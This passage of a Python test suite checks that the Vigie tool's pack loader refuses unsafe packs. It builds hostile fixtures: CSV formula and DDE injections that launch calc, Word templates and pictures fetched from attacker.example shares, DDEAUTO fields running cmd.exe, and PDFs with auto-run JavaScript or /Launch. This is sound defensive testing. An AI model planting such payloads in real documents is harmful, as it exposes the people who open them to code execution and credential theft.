"""Packs: loading and checking them, the mapping library, the web build and the translations."""

from __future__ import annotations

import base64
import contextlib
import io
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys
import zipfile
import zlib
from pathlib import Path

import pytest

from vigie import cli, packs, safeio
from vigie.assess import questionnaire as q
from vigie.assess.engine import assess
from vigie.assess.knowledge import default_knowledge
from vigie.assess.links import LinksError, read_links, read_rows, records_from_rows
from vigie.assess.render import (
    CSP_MARK,
    payload,
    render_html,
    script_hashes,
    with_script_hashes,
)
from vigie.assess.suggest import (
    map_questionnaire,
    merge_keywords,
    normalize,
    normalized_keywords,
    raw_keywords,
)
from vigie.packs import (
    BUNDLED,
    MANIFEST,
    PackError,
    downloads,
    find_pack,
    load_pack,
)
from vigie.packs.messages import catalog, missing
from vigie.packs.theme import ThemeError, check_template, check_theme, default_theme
from vigie.web import build, content_security_policy

ROOT = Path(__file__).resolve().parents[1]
EXAMPLE = ROOT / "examples" / "pack"
NODE = shutil.which("node")


@pytest.fixture
def pack_dir(tmp_path: Path) -> Path:
    target = tmp_path / "pack"
    shutil.copytree(EXAMPLE, target)
    return target


def manifest(path: Path) -> dict:
    return json.loads((path / MANIFEST).read_text(encoding="utf-8"))


def write_manifest(path: Path, data: dict) -> None:
    (path / MANIFEST).write_text(json.dumps(data), encoding="utf-8")


def zipped(folder: Path, target: Path, prefix: str = "") -> Path:
    with zipfile.ZipFile(target, "w", zipfile.ZIP_DEFLATED) as archive:
        for path in sorted(folder.rglob("*")):
            if path.is_file():
                archive.write(path, prefix + path.relative_to(folder).as_posix())
    return target


REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def _rels(*rels: tuple[str, str, str]) -> str:
    """A .rels part: (type, target, mode) for each relationship."""
    body = "".join(
        f'<Relationship Id="rId{n}" Type="{kind}" Target="{target}"'
        + (f' TargetMode="{mode}"' if mode else "")
        + "/>"
        for n, (kind, target, mode) in enumerate(rels, start=1)
    )
    return (
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.'
        f'openxmlformats.org/package/2006/relationships">{body}</Relationships>'
    )


def _package(
    master: tuple = (), presentation: tuple = (), slide: tuple = (), parts: dict | None = None
) -> bytes:
    """A PowerPoint package with a master and a slide, and more relationships where asked."""
    files = {
        "[Content_Types].xml": "<Types/>",
        "_rels/.rels": _rels((REL + "officeDocument", "ppt/presentation.xml", "")),
        "ppt/presentation.xml": "<p:presentation/>",
        "ppt/_rels/presentation.xml.rels": _rels(
            (REL + "slideMaster", "slideMasters/slideMaster1.xml", ""),
            (REL + "slide", "slides/slide1.xml", ""),
            *presentation,
        ),
        "ppt/slideMasters/slideMaster1.xml": "<p:sldMaster/>",
        "ppt/slideMasters/_rels/slideMaster1.xml.rels": _rels(
            (REL + "theme", "../theme/theme1.xml", ""), *master
        ),
        "ppt/theme/theme1.xml": "<a:theme/>",
        "ppt/slides/slide1.xml": "<p:sld/>",
        "ppt/slides/_rels/slide1.xml.rels": _rels(
            (REL + "slideLayout", "../slideLayouts/slideLayout1.xml", ""), *slide
        ),
        **(parts or {}),
    }
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, text in files.items():
            archive.writestr(name, text)
    return buffer.getvalue()


def _rewrite(data: bytes, name: str, method: int | None = None, old=b"", new=b"") -> bytes:
    """``data``, a .zip, with the compression method of ``name`` or some of its bytes changed."""
    info = zipfile.ZipFile(io.BytesIO(data)).getinfo(name)
    out = bytearray(data.replace(old, new) if old else data)
    if method is not None:
        struct.pack_into("<H", out, info.header_offset + 8, method)
        central = out.index(b"PK\x01\x02")
        while out[central + 46 : central + 46 + len(name)] != name.encode():
            central = out.index(b"PK\x01\x02", central + 4)
        struct.pack_into("<H", out, central + 10, method)
    return bytes(out)


def _zip_of(entries: dict[str, bytes], method: int = zipfile.ZIP_DEFLATED) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", method) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def zlib_of(data: bytes) -> bytes:
    """``data`` deflated as a .zip stores it (raw, without a zlib header)."""
    packer = zlib.compressobj(zlib.Z_DEFAULT_COMPRESSION, zlib.DEFLATED, -15)
    return packer.compress(data) + packer.flush()


# --------------------------------------------------------------------------- the example


def test_the_example_pack_loads_whole():
    pack = load_pack(EXAMPLE)
    assert (pack.id, pack.name, pack.version) == ("example", "Example pack", "1.0.0")
    assert pack.warnings == ()
    assert [x.id for x in pack.questionnaires] == ["short-interview"]
    assert len(pack.questionnaires[0].questionnaire.controls) == 12
    assert len(pack.library) == 12  # one link per row: two wordings map to two mitigations
    assert {r.source for r in pack.library} == {"library"}
    assert pack.library[0].reviewer == "Security team" and pack.library[0].date == "2026-11-02"
    assert {p.id for p in pack.presets} == {"ransomware-review", "ai-attacks"}
    assert pack.downloads[0].name == "interview-guide.md"
    assert pack.theme["colors"]["accent"] == "#0f766e"
    assert pack.theme["logo"]["pixels"] == [192, 48]
    assert base64.b64decode(pack.theme["logo"]["png"]).startswith(b"\x89PNG")
    described = pack.describe()
    assert described["library"] == 12 and "data" not in json.dumps(described)
    # The pages' part of the theme: the logo of the report is theirs too.
    assert pack.theme["page"]["logo"].startswith("data:image/png;base64,")
    assert pack.theme["page"]["light"]["accent"] == "#0f766e"


@pytest.mark.parametrize("prefix", ["", "example-pack/"])
def test_a_zipped_pack_reads_like_its_folder(tmp_path, prefix):
    archive = zipped(EXAMPLE, tmp_path / "pack.zip", prefix)
    folder, packed = load_pack(EXAMPLE), load_pack(archive)
    assert packed.describe() == folder.describe()
    assert packed.theme == folder.theme


def test_which_pack_is_used(tmp_path, monkeypatch, pack_dir):
    """--pack, then VIGIE_PACK, then the data folder's pack (a folder or pack.zip), then the
    pack bundled in the app."""
    monkeypatch.delenv("VIGIE_PACK", raising=False)
    monkeypatch.setenv("VIGIE_DATA_DIR", str(tmp_path / "data"))
    assert find_pack() is None
    bundle = tmp_path / "bundle"
    shutil.copytree(EXAMPLE, bundle / BUNDLED)
    data = manifest(bundle / BUNDLED)
    write_manifest(bundle / BUNDLED, {**data, "id": "bundled"})
    monkeypatch.setattr(sys, "_MEIPASS", str(bundle), raising=False)
    assert find_pack().id == "bundled"
    (tmp_path / "data").mkdir()
    zipped(EXAMPLE, tmp_path / "data" / "pack.zip")
    assert find_pack().id == "example"
    shutil.copytree(pack_dir, tmp_path / "data" / "pack")
    write_manifest(tmp_path / "data" / "pack", {**manifest(pack_dir), "id": "installed"})
    assert find_pack().id == "installed"
    write_manifest(pack_dir, {**manifest(pack_dir), "id": "from-env"})
    monkeypatch.setenv("VIGIE_PACK", str(pack_dir))
    assert find_pack().id == "from-env"
    assert find_pack(EXAMPLE).id == "example"  # --pack wins


# --------------------------------------------------------------------------- checks


@pytest.mark.parametrize(
    ("change", "message"),
    [
        ({"pack_format": 2}, "for a newer Vigie"),
        ({"pack_format": "1"}, "pack_format must be 1"),
        ({"id": "Not An Id"}, "id must be"),
        ({"name": ""}, "name is required"),
        ({"version": "1.0 beta"}, "not a version number"),
        ({"theme": "../outside.json"}, "must stay inside the pack"),
        ({"theme": "/etc/passwd"}, "must stay inside the pack"),
        ({"theme": "C:/windows/x.json"}, "must stay inside the pack"),
        ({"theme": "theme\\theme.json"}, "use / between folders"),
        ({"mappings": ["missing.csv"]}, "no such file"),
        ({"locales": {"FR": "x.json"}}, "language code"),
        ({"default_locale": "de"}, "neither a language of Vigie"),
        ({"presets": [{"id": "a", "title": "A", "rule": "average"}]}, "strongest or weakest"),
        ({"presets": [{"id": "a", "title": "A", "questionnaire": "nope"}]}, "not in the pack"),
        ({"presets": [{"id": "a", "title": "A", "ai_offense": "yes"}]}, "true or false"),
        ({"downloads": [{"title": "x", "file": "vigie-pack.json"}]}, "a download is one of"),
        ({"questionnaires": [{"id": "x", "title": "X", "file": "theme/logo.png"}]}, "use a .csv"),
    ],
)
def test_a_wrong_manifest_is_refused_with_a_reason(pack_dir, change, message):
    data = manifest(pack_dir)
    data.update(change)
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match=re.escape(message)):
        load_pack(pack_dir)


def test_unknown_entries_only_warn(pack_dir):
    data = manifest(pack_dir)
    data["future_feature"] = True
    write_manifest(pack_dir, data)
    assert any("future_feature" in w for w in load_pack(pack_dir).warnings)


@pytest.mark.skipif(os.name == "nt", reason="symbolic links need rights on Windows")
def test_a_link_in_a_folder_pack_is_refused(pack_dir, tmp_path):
    secret = tmp_path / "secret.json"
    secret.write_text("{}", encoding="utf-8")
    (pack_dir / "theme" / "theme.json").unlink()
    (pack_dir / "theme" / "theme.json").symlink_to(secret)
    with pytest.raises(PackError, match="links are not allowed"):
        load_pack(pack_dir)
    shutil.rmtree(pack_dir / "theme")
    (pack_dir / "theme").symlink_to(tmp_path, target_is_directory=True)
    with pytest.raises(PackError, match="links are not allowed"):
        load_pack(pack_dir)


THEMED = json.dumps({"pack_format": 1, "id": "z", "name": "Z", "theme": "theme.json"}).encode()


@pytest.mark.parametrize(
    "damage",
    [
        # A byte changed in a stored file: its CRC no longer matches.
        lambda: _rewrite(
            _zip_of({MANIFEST: THEMED, "theme.json": b'{"name": "X"}'}, zipfile.ZIP_STORED),
            "theme.json",
            old=b'{"name": "X"}',
            new=b'{"name": "Y"}',
        ),
        # A compression method zipfile does not know.
        lambda: _rewrite(
            _zip_of({MANIFEST: THEMED, "theme.json": b'{"name": "X"}'}, zipfile.ZIP_STORED),
            "theme.json",
            method=99,
        ),
        # A deflated stream that does not inflate.
        lambda: _rewrite(
            _zip_of({MANIFEST: THEMED, "theme.json": b'{"name": "X"}' + b" " * 400}),
            "theme.json",
            method=zipfile.ZIP_DEFLATED,
            old=zlib_of(b'{"name": "X"}' + b" " * 400)[:6],
            new=b"\xff" * 6,
        ),
        # The central directory names a compression the entry does not use.
        lambda: _rewrite(
            _zip_of({MANIFEST: THEMED, "theme.json": b'{"name": "X"}'}, zipfile.ZIP_STORED),
            "theme.json",
            method=zipfile.ZIP_BZIP2,
        ),
    ],
)
def test_a_damaged_zip_is_a_pack_error(tmp_path, capsys, damage):
    archive = tmp_path / "damaged.zip"
    archive.write_bytes(damage())
    with pytest.raises(PackError, match="damaged"):
        load_pack(archive)
    assert run("pack", "check", str(archive)) == 1
    assert "damaged" in capsys.readouterr().err
    code = run("assess", "--pack", str(archive), "-o", str(tmp_path / "o"), "--no-open")
    assert code == 2 and "damaged" in capsys.readouterr().err


def _workbook(sheet: str, shared: str = "", method: int = zipfile.ZIP_DEFLATED) -> bytes:
    """An .xlsx workbook with one sheet, its XML as given."""
    ns = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"'
    return _zip_of(
        {
            "xl/workbook.xml": f'<workbook {ns} xmlns:r="http://schemas.openxmlformats.org/'
            'officeDocument/2006/relationships"><sheets><sheet name="Q" r:id="rId1"/>'
            "</sheets></workbook>",
            "xl/_rels/workbook.xml.rels": _rels((REL + "worksheet", "worksheets/sheet1.xml", "")),
            "xl/worksheets/sheet1.xml": sheet,
            **({"xl/sharedStrings.xml": shared} if shared else {}),
        },
        method,
    )


@pytest.mark.parametrize(
    "workbook",
    [
        _workbook("<worksheet><sheetData><row>"),  # XML cut short
        _workbook(
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            '<sheetData><row r="1"><c r="A1" t="s"><v>one</v></c></row></sheetData></worksheet>'
        ),  # a shared string that is not a number
        _rewrite(
            _workbook("<worksheet/>", method=zipfile.ZIP_STORED),
            "xl/worksheets/sheet1.xml",
            old=b"<worksheet/>",
            new=b"<worksheet!>",
        ),  # a bad CRC
    ],
)
def test_a_damaged_workbook_is_a_questionnaire_error(tmp_path, pack_dir, capsys, workbook):
    with pytest.raises(q.QuestionnaireError):
        q.parse_bytes(workbook, "audit.xlsx")
    (pack_dir / "questionnaires" / "audit.xlsx").write_bytes(workbook)
    data = manifest(pack_dir)
    data["questionnaires"].append(
        {"id": "audit", "title": "Audit", "file": "questionnaires/audit.xlsx"}
    )
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match=r"audit\.xlsx"):
        load_pack(pack_dir)
    (tmp_path / "audit.xlsx").write_bytes(workbook)
    code = run("assess", str(tmp_path / "audit.xlsx"), "-o", str(tmp_path / "o"), "--no-open")
    assert code == 2 and "workbook is damaged" in capsys.readouterr().err


def test_a_file_named_many_times_is_read_once_and_counted_each_time(pack_dir, monkeypatch):
    loads = []
    original = packs._Folder._load

    def counted(self, name, limit):
        loads.append(name)
        return original(self, name, limit)

    monkeypatch.setattr(packs._Folder, "_load", counted)
    (pack_dir / "downloads" / "big.pdf").write_bytes(b"%PDF-1.7\n" + b"0" * (3 * 1024 * 1024))
    data = manifest(pack_dir)
    data["downloads"] = [{"title": f"Copy {n}", "file": "downloads/big.pdf"} for n in range(30)]
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match="add up to more than 60 MB"):
        load_pack(pack_dir)
    assert loads.count("downloads/big.pdf") == 1
    data["downloads"] = data["downloads"][:5]
    write_manifest(pack_dir, data)
    assert len(load_pack(pack_dir).downloads) == 5


def test_a_folder_pack_has_the_file_cap_of_a_zip(pack_dir, monkeypatch):
    monkeypatch.setattr(packs, "MAX_FILES", 3)
    with pytest.raises(PackError, match="uses more than 3 files"):
        load_pack(pack_dir)
    data = manifest(pack_dir)
    codes = [f"a{chr(97 + n // 26)}{chr(97 + n % 26)}" for n in range(packs.MAX_ITEMS + 1)]
    data["locales"] = dict.fromkeys(codes, "missing.json")
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match="locales has more than"):
        load_pack(pack_dir)


def test_only_the_files_of_the_pack_folder_count_in_a_zip(tmp_path):
    archive = tmp_path / "finder.zip"
    with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as out:
        for path in sorted(EXAMPLE.rglob("*")):
            if path.is_file():
                name = "top/" + path.relative_to(EXAMPLE).as_posix()
                out.write(path, name)
                out.writestr("__MACOSX/" + name.rsplit("/", 1)[0] + "/._" + path.name, b"\0")
        out.writestr("top/._vigie-pack.json", b"\0")
        out.writestr("README", b"beside the pack")
        out.writestr("toppy.md", b"beside the pack too")
    pack = load_pack(archive)
    assert pack.describe() == load_pack(EXAMPLE).describe()
    files = packs._Zip(archive).files
    assert "ME" not in files and "y.md" not in files and "README" not in files
    assert not any(name.startswith(("__MACOSX", "._")) or "/._" in name for name in files)


def test_a_missing_file_is_not_called_invalid_json(pack_dir):
    data = manifest(pack_dir)
    data["theme"] = "theme/missing.json"
    write_manifest(pack_dir, data)
    with pytest.raises(PackError) as caught:
        load_pack(pack_dir)
    assert "no such file in the pack" in str(caught.value)
    assert "not valid JSON" not in str(caught.value)
    (pack_dir / "theme" / "deep.json").write_text("[" * 100_000 + "]" * 100_000)
    data["theme"] = "theme/deep.json"
    write_manifest(pack_dir, data)
    # Refused for its depth, whether the parser could have gone that deep or not.
    with pytest.raises(PackError, match=r"deep\.json: nested more than 64 levels deep"):
        load_pack(pack_dir)


def test_a_zip_cannot_escape_or_explode(tmp_path):
    good = json.dumps({"pack_format": 1, "id": "z", "name": "Z"})

    def make(name: str, entries: list[tuple[zipfile.ZipInfo | str, bytes]]) -> Path:
        path = tmp_path / name
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr(MANIFEST, good)
            for info, data in entries:
                archive.writestr(info, data)
        return path

    with pytest.raises(PackError, match="must stay inside"):
        load_pack(make("slip.zip", [("../evil.json", b"{}")]))
    link = zipfile.ZipInfo("theme.json")
    link.external_attr = (stat.S_IFLNK | 0o777) << 16
    with pytest.raises(PackError, match="links are not allowed"):
        load_pack(make("link.zip", [(link, b"/etc/passwd")]))
    with pytest.raises(PackError, match="expands too much"):
        load_pack(make("bomb.zip", [("a.csv", b"0" * 5_000_000)]))
    with pytest.raises(PackError, match="not a zip"):
        (tmp_path / "bad.zip").write_bytes(b"not a zip")
        load_pack(tmp_path / "bad.zip")
    with pytest.raises(PackError, match="not a zip"):
        (tmp_path / "torn.zip").write_bytes(make("whole.zip", []).read_bytes()[:-8])
        load_pack(tmp_path / "torn.zip")
    assert load_pack(make("ok.zip", [])).id == "z"


def test_the_entries_of_a_zip_are_counted_before_it_is_opened(tmp_path, monkeypatch):
    """zipfile indexes every entry of a .zip when it opens it: a pack of a million empty
    entries would cost gigabytes before any check. They are counted from the end of the
    archive first (vigie.safeio.check_zip_directory)."""
    archive = tmp_path / "many.zip"
    with zipfile.ZipFile(archive, "w") as out:
        out.writestr(MANIFEST, json.dumps({"pack_format": 1, "id": "z", "name": "Z"}))
        for n in range(packs.MAX_FILES):
            out.writestr(f"f/{n}.csv", b"")
    opened = []

    class Spy(zipfile.ZipFile):
        def __init__(self, *args, **kwargs):
            opened.append(args)
            super().__init__(*args, **kwargs)

    monkeypatch.setattr(zipfile, "ZipFile", Spy)
    with pytest.raises(PackError, match=f"more than {packs.MAX_FILES} files"):
        load_pack(archive)
    assert opened == []


def test_the_json_of_a_pack_is_read_within_limits(pack_dir):
    """A locale of empty objects would turn into millions of Python objects: refused before
    it is parsed (vigie.safeio.load_json), whatever key holds them."""
    data = manifest(pack_dir)
    data["locales"] = {"de": "locales/de.json"}
    write_manifest(pack_dir, data)
    empty = ",".join(["{}"] * 600_000)
    (pack_dir / "locales" / "de.json").write_text('{"_comment": [' + empty + "]}")
    with pytest.raises(PackError, match=r"de\.json: more than 500,000 objects and arrays"):
        load_pack(pack_dir)


def test_a_mapping_library_is_read_and_parsed_once(pack_dir, monkeypatch):
    reads: list[str] = []
    original = packs._Files.read

    def counted(self, name, limit=packs.MAX_FILE_BYTES):
        reads.append(name)
        return original(self, name, limit)

    monkeypatch.setattr(packs._Files, "read", counted)
    links = [{"control": "", "title": "MFA", "target": "M1032"}]
    (pack_dir / "mappings" / "more.json").write_text(json.dumps({"links": links}))
    data = manifest(pack_dir)
    data["mappings"] = ["mappings/library.csv", "mappings/more.json"]
    write_manifest(pack_dir, data)
    assert len(load_pack(pack_dir).library) == 13
    assert reads.count("mappings/more.json") == 1 and reads.count("mappings/library.csv") == 1
    # Named twice, a library would be parsed twice and its links embedded twice in each page.
    data["mappings"] = ["mappings/library.csv", "mappings/more.json", "mappings/library.csv"]
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match=r"mappings names mappings/library\.csv twice"):
        load_pack(pack_dir)


def test_the_links_of_a_pack_are_capped(pack_dir, monkeypatch):
    monkeypatch.setattr(packs, "MAX_LINKS", 11)
    with pytest.raises(PackError, match=r"library\.csv: .* more than 11 links"):
        load_pack(pack_dir)
    monkeypatch.setattr(packs, "MAX_LINKS", 12)
    assert len(load_pack(pack_dir).library) == 12


def _workbook_of(rows: list[list[str]]) -> bytes:
    """An .xlsx workbook with one sheet of these rows, as inline strings."""
    cells = "".join(
        f'<row r="{r}">'
        + "".join(
            f'<c r="{chr(65 + c)}{r}" t="inlineStr"><is><t>{value}</t></is></c>'
            for c, value in enumerate(row)
        )
        + "</row>"
        for r, row in enumerate(rows, 1)
    )
    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    return _workbook(f'<worksheet xmlns="{ns}"><sheetData>{cells}</sheetData></worksheet>')


def test_a_pack_library_is_read_as_links_reads_it(pack_dir):
    """JSON, Excel and CSV, by the suffix of the file; a link that does not say who made it
    comes from the library, whatever the format."""
    rows = [["control", "target"], ["MFA on remote access", "M1032"]]
    (pack_dir / "mappings" / "review.xlsx").write_bytes(_workbook_of(rows))
    (pack_dir / "mappings" / "more.json").write_text(
        json.dumps({"links": [{"control": "Backups", "target": "M1053"}]})
    )
    data = manifest(pack_dir)
    data["mappings"] = ["mappings/review.xlsx", "mappings/more.json"]
    write_manifest(pack_dir, data)
    library = load_pack(pack_dir).library
    assert [(r.control, r.target, r.source) for r in library] == [
        ("MFA on remote access", "M1032", "library"),
        ("Backups", "M1053", "library"),
    ]
    # A workbook that is not one says which file it is.
    (pack_dir / "mappings" / "review.xlsx").write_bytes(b"PK\x03\x04 not a workbook")
    with pytest.raises(PackError, match=r"mappings/review\.xlsx"):
        load_pack(pack_dir)


@pytest.mark.parametrize(
    "name",
    [
        "downloads/H:/Documents/pw.md",  # a drive further down the path
        "downloads/guide.md:hidden",  # a stream
        "downloads/NUL",
        "downloads/con.md",
        "aux/guide.md",
        "downloads/COM1.txt",
        "downloads/con .md",  # spaces before the extension: still the device
        "downloads/COM1 .txt",
        "downloads/nul  .csv",
        "downloads/guide.md.",
        "downloads/guide.md ",
        "downloads/a|b.md",
        "downloads/what?.md",
        "downloads/a\x1bb.md",
        ".",
    ],
)
def test_a_path_names_the_same_file_on_every_system(pack_dir, name):
    """On Windows, ``downloads/H:/x`` joins as a path on the drive H:, ``NUL`` is a device and
    ``guide.md.`` is ``guide.md``: none of them is a name of the pack."""
    data = manifest(pack_dir)
    data["downloads"] = [{"title": "Guide", "file": name}]
    write_manifest(pack_dir, data)
    with pytest.raises(PackError, match=r"must stay inside the pack|is not a valid path"):
        load_pack(pack_dir)


def test_a_junction_in_a_folder_pack_is_refused(pack_dir, monkeypatch):
    """A junction is no symbolic link for S_ISLNK: Windows tells it by its reparse tag."""
    original = Path.lstat
    junction = pack_dir.resolve() / "theme"

    def lstat(self):
        if self == junction:
            return type(
                "Junction", (), {"st_mode": stat.S_IFDIR | 0o755, "st_reparse_tag": 0xA0000003}
            )()
        return original(self)

    monkeypatch.setattr(Path, "lstat", lstat)
    with pytest.raises(PackError, match=r"theme/theme\.json: links are not allowed"):
        load_pack(pack_dir)
    assert (
        packs.is_link(type("Cloud", (), {"st_mode": stat.S_IFREG, "st_reparse_tag": 0x9000001A})())
        is False
    )  # a file a sync client keeps in the cloud is a file


def test_a_file_of_a_folder_pack_must_be_inside_it(pack_dir, tmp_path, monkeypatch):
    """Whatever the walk misses, the file a path leads to is checked to be in the pack."""
    original = Path.resolve
    outside = tmp_path / "elsewhere.json"

    def resolve(self, strict=False):
        found = original(self, strict=strict)
        return outside if found.name == "theme.json" else found

    monkeypatch.setattr(Path, "resolve", resolve)
    with pytest.raises(PackError, match=r"theme/theme\.json: leads outside the pack"):
        load_pack(pack_dir)


def test_the_manifest_of_a_pack_names_its_folder(pack_dir, tmp_path, monkeypatch):
    assert load_pack(pack_dir / MANIFEST).id == "example"
    old = tmp_path / "old"
    old.mkdir()
    (old / "pack.json").write_text("{}", encoding="utf-8")
    with pytest.raises(PackError, match="Vigie no longer reads"):
        load_pack(old / "pack.json")
    monkeypatch.setenv("VIGIE_PACK", str(old / "pack.json"))
    with pytest.raises(PackError, match="Vigie no longer reads"):
        find_pack()


def _document(rels: dict[str, str], parts: dict[str, str] | None = None) -> bytes:
    """A Word document with these relationships parts, and more parts where asked."""
    return _zip_of(
        {
            "[Content_Types].xml": "<Types/>",
            "_rels/.rels": _rels((REL + "officeDocument", "word/document.xml", "")),
            "word/document.xml": "<w:document/>",
            **rels,
            **(parts or {}),
        }
    )


def _pdf(*objects: bytes) -> bytes:
    body = b"".join(b"%d 0 obj\n%s\nendobj\n" % (n, o) for n, o in enumerate(objects, 1))
    return b"%PDF-1.7\n" + body + b"trailer\n<< /Root 1 0 R >>\n%%EOF\n"


def _object_stream(objects: bytes, offsets: bytes = b"2 0 ") -> bytes:
    """An object stream that holds ``objects``, after the numbers and offsets that start it."""
    data = zlib.compress(offsets + objects)
    head = b"<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length %d >>" % len(data)
    return head + b"\nstream\n" + data + b"\nendstream"


CATALOG = b"<< /Type /Catalog /Pages 2 0 R >>"
JAVASCRIPT = b"<< /S /JavaScript /JS (app.alert(1)) >>"
SETTINGS = "word/_rels/settings.xml.rels"
GOOD_DOWNLOADS = {
    "plain.csv": b"control,level,note\nMFA,-2,'=kept as text\nBackups,+3.5,-\n",
    "links.docx": _document(
        {
            "word/_rels/document.xml.rels": _rels(
                (REL + "hyperlink", "https://example.com/", "External")
            )
        }
    ),
    "plain.pdf": _pdf(CATALOG, b"<< /Type /Pages /Kids [] /Count 0 >>"),
    "packed.pdf": _pdf(CATALOG, _object_stream(b"<< /Type /Pages /Kids [] /Count 0 >>")),
    "picture.pdf": _pdf(CATALOG, b"<< /Length 9 >>\nstream\n/JS\n\xff/AA>\x01\nendstream"),
}
BAD_DOWNLOADS = {
    "hyperlink.csv": (b'control\n=HYPERLINK("http://x/","x")\n', "run as a formula"),
    "dde.csv": (b"a,b\nx,=cmd|' /C calc'!A0\n", "run as a formula"),
    "semicolons.csv": (b"a,b\nx;@SUM(1+1)*cmd|' /C calc'!A0,y\n", "run as a formula"),
    "template.docx": (
        _document(
            {
                SETTINGS: _rels(
                    (REL + "attachedTemplate", "file://attacker.example/share/t.dotm", "External")
                )
            }
        ),
        "uses attachedTemplate",
    ),
    "picture.docx": (
        _document(
            {
                "word/_rels/document.xml.rels": _rels(
                    (REL + "image", "file://attacker.example/share/x.png", "External")
                )
            }
        ),
        "may only link to web pages",
    ),
    "macro.docx": (
        _document({}, {"word/vbaProject.bin": "vba"}),
        "is an embedded object, a control, a macro",
    ),
    "linked.xlsx": (
        _document({}, {"xl/externalLinks/externalLink1.xml": "<externalLink/>"}),
        "a link to another file",
    ),
    "connected.xlsx": (
        _document({}, {"xl/connections.xml": "<connections/>"}),
        "a link to another file",
    ),
    "doctype.docx": (
        _document({SETTINGS: '<!DOCTYPE r [<!ENTITY x "y">]><Relationships/>'}),
        "declares a DOCTYPE",
    ),
    "opens.pdf": (_pdf(b"<< /Type /Catalog /OpenAction 2 0 R >>", JAVASCRIPT), "/OpenAction"),
    "escaped.pdf": (_pdf(b"<< /Type /Catalog /Names << /J#61vaScript 2 0 R >> >>"), "/JavaScript"),
    "launch.pdf": (_pdf(CATALOG, b"<< /S /Launch /F (calc.exe) >>"), "/Launch"),
    "attached.pdf": (_pdf(CATALOG, b"<< /Type /EmbeddedFile /Length 0 >>"), "/EmbeddedFile"),
    "hidden.pdf": (_pdf(CATALOG, _object_stream(JAVASCRIPT)), "/JavaScript"),
    # Rows of a PNG predictor: a filter byte before each, which splits the names.
    "predicted.pdf": (
        _pdf(CATALOG, _object_stream(b"\x002 0 << /S /Java\x00Script >>", offsets=b"")),
        "an object stream Vigie cannot read",
    ),
    "torn.pdf": (
        _pdf(CATALOG, _object_stream(JAVASCRIPT)[:-30] + b"\nendstream"),
        "shorter than its /Length",
    ),
    "unmeasured.pdf": (
        _pdf(
            CATALOG,
            re.sub(rb" /Length \d+", b"", _object_stream(JAVASCRIPT)[:-30]) + b"\nendstream",
        ),
        "ends before",
    ),
}


WORD = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"


def _word(body: str, **parts: str | bytes) -> bytes:
    """A Word document whose paragraph holds ``body``, with more parts where asked."""
    xml = f'<w:document xmlns:w="{WORD}"><w:body><w:p>{body}</w:p></w:body></w:document>'
    return _document({}, {"word/document.xml": xml, **parts})


def _field(*instruction: str, p: str = "w") -> str:
    """A complex field: its instruction in one instrText run per item, then its result."""
    runs = "".join(
        f'<{p}:r><{p}:instrText xml:space="preserve">{text}</{p}:instrText></{p}:r>'
        for text in instruction
    )
    return (
        f'<{p}:r><{p}:fldChar {p}:fldCharType="begin"/></{p}:r>{runs}'
        f'<{p}:r><{p}:fldChar {p}:fldCharType="separate"/></{p}:r><{p}:r><{p}:t>x</{p}:t></{p}:r>'
        f'<{p}:r><{p}:fldChar {p}:fldCharType="end"/></{p}:r>'
    )


def _simple(instruction: str) -> str:
    return f'<w:fldSimple w:instr="{instruction}"><w:r><w:t>x</w:t></w:r></w:fldSimple>'


def _settings(value: str) -> str:
    return f'<w:settings xmlns:w="{WORD}"><w:updateFields w:val="{value}"/></w:settings>'


GOOD_DOWNLOADS |= {
    # Page numbers, a table of contents, links to a web page and inside the document, and
    # the names of refused fields in its text: kept.
    "fields.docx": _word(
        _field(" PAGE ")
        + _simple(r" TOC \o &quot;1-3&quot; ")
        + _field(' HYPERLINK "https://example.com/" ')
        + _field(r' HYPERLINK \l "_Toc1" ')
        + "<w:r><w:t>DDE, DDEAUTO and INCLUDEPICTURE are field names.</w:t></w:r>",
        **{"word/settings.xml": _settings("false")},
    ),
    # A name that goes on is another name: /JavaScriptX, /JS0.
    "names.pdf": _pdf(CATALOG, b"<< /JavaScriptX 1 /JS0 2 /Launcher (x) >>"),
}
BAD_DOWNLOADS |= {
    # INCLUDEPICTURE loads a picture from a share when the document opens: split over runs.
    "picture-field.docx": (
        _word(_field(" INCLUDE", r'PICTURE "\\\\attacker\\share\\x.png" \d ')),
        "holds the field INCLUDEPICTURE",
    ),
    "text-field.docx": (
        _word(_simple(r" INCLUDETEXT &quot;C:\\\\secret.docx&quot; ")),
        "holds the field INCLUDETEXT",
    ),
    # DDEAUTO runs a program: in a footer, with another prefix for Word's namespace.
    "footer.docx": (
        _word(
            "",
            **{
                "word/footer1.xml": f'<x:ftr xmlns:x="{WORD}"><x:p>'
                + _field(r'ddeauto c:\\windows\\system32\\cmd.exe "/k calc"', p="x")
                + "</x:p></x:ftr>"
            },
        ),
        "holds the field DDEAUTO",
    ),
    # The main document where Word finds it, not under word/, and in UTF-16.
    "elsewhere.docx": (
        _document(
            {},
            {
                "doc/main.xml": (
                    '<?xml version="1.0" encoding="UTF-16"?>'
                    f'<w:document xmlns:w="{WORD}"><w:body><w:p>{_field(" DDE cmd x ")}'
                    "</w:p></w:body></w:document>"
                ).encode("utf-16")
            },
        ),
        "holds the field DDE,",
    ),
    # { { QUOTE 68 68 69 } ... } writes DDE: a field whose type another field writes.
    "quoted.docx": (
        _word(
            '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
            + _field(" QUOTE 68 68 69 ")
